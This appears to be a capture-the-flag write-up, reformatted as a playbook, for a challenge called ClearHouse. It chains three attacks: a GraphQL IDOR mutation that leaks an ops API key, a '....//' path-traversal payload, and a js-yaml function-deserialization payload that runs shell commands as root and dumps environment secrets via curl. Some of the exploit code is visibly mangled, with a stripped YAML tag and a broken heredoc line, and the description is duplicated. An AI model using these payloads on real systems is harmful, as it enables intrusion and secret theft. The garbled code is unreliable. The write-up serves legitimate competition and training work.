# ClearHouse — GraphQL IDOR to ops key, then path traversal and YAML RCE

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A3554F19AC79B355`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: CLEARHOUSE.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/CLEARHOUSE.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

ClearHouse is a small merchant settlement platform: merchants register, request payouts, and can file a correction referencing an earlier payout if one was double-counted. The handout is the gateway source (server.js). The platform exposes a merchant API plus an internal ops surface and a separate report-rendering service. The flag is in the report-core process environment.

## Concept

ClearHouse is a small merchant settlement platform: merchants register, request payouts, and can file a correction referencing an earlier payout if one was double-counted. The handout is the gateway source (server.js). The platform exposes a merchant API plus an internal ops surface and a separate report-rendering service. The flag is in the report-core process environment.

## Objective

Reproduce the documented solution for ClearHouse — GraphQL IDOR to ops key, then path traversal and YAML RCE and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Bug 1 — GraphQL IDOR leaks the ops API key
- Bug 2 — single-pass `../` filter in the template download
- Bug 3 — YAML full-schema deserialization in report-core
- 3. YAML function execution

## Tools

curl, file

## Phases

### analysis: Bug 1 — GraphQL IDOR leaks the ops API key

createPayout does not check that the caller owns the payout referenced by correctsPayoutId, and the Payout.corrects resolver returns the related merchant object — including its apiKey: <REDACTED_SECRET> id 1 is seeded to ops-internal, so the response contains the ops key:

Documented artifact:
mutation {
  createPayout(amount: 1, correctsPayoutId: "1") {
    corrects {
      merchant {
        id
        role
        apiKey
      }
    }
  }
}

**Expected:** ck_8a287204485346610208c0039af9bc771dd1382c

### analysis: Bug 2 — single-pass `../` filter in the template download

The ops handler sanitises the template name with one replace: String.prototype.replace with a string pattern removes only the first occurrence. The payload: after the first ../ removal becomes ../..//..//config/internal-secrets.json. Resolved from assets/templates/receipts, that climbs three levels to the application root and reads config/internal-secrets.json:

```js
const safe = name.replace('../', '');
const target = path.join(TEMPLATE_DIR, safe);
```

**Expected:** ....//..//..//config/internal-secrets.json
...
{"reportCoreToken":"f8d5e41b70726cb70a7c63ccf76038c5138daccfe1202500"}

### analysis: Bug 3 — YAML full-schema deserialization in report-core

/ops/render-report relays the request body to report-core, which parses it as YAML with js-yaml's full schema. The service blocks the shorthand !!js/function tag, but js-yaml also accepts the verbatim tag spelling for the same type: The verbatim tag resolves to the same js/function type, and report-core invokes the function while rendering the document. The function runs as root inside the report-core container; process.env contains FLAG.

Documented artifact:
x: ! |
  function () {
    return process.env.FLAG;
  }

### analysis: 3. YAML function execution

The response contains the report-core environment and command output: The flag is FLAG in process.env:

```bash
TOK=f8d5e41b70726cb70a7c63ccf76038c5138daccfe1202500
cat > /tmp/yaml_fn.txt  |
  function () {
    var out = 'ENV=' + JSON.stringify(process.env) + '\n';
    try {
      var req = (process.mainModule && process.mainModule.require)
        ? process.mainModule.require.bind(process.mainModule)
        : (typeof require !== 'undefined' ? require : null);
      if (req) {
        out += 'CMD=' + req('child_process').execSync(
          'id; hostname; cat /flag /flag.txt /app/flag.txt /app/flag 2>/dev/null'
        ).toString();
      } else { out += 'NO_REQUIRE'; }
    } catch (e) { out += 'ERR=' + e.message; }
    return out;
  }
EOF

curl -s -X POST http://{target_ip}:3004/ops/render-report \
  -H "x-api-key: $OPS" \
  -H "x-report-core-token: $TOK" \
  -H 'Content-Type: text/plain' \
  --data-binary @/tmp/yaml_fn.txt
```

**Expected:** ENV={"NODE_VERSION":"20.20.2","HOSTNAME":"b2632a3c2d3f",...,"FLAG":"<REDACTED_FLAG>",...}
CMD=uid=0(root) gid=0(root) groups=0(root),...
...
<REDACTED_FLAG>

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `CLEARHOUSE.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/CLEARHOUSE.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
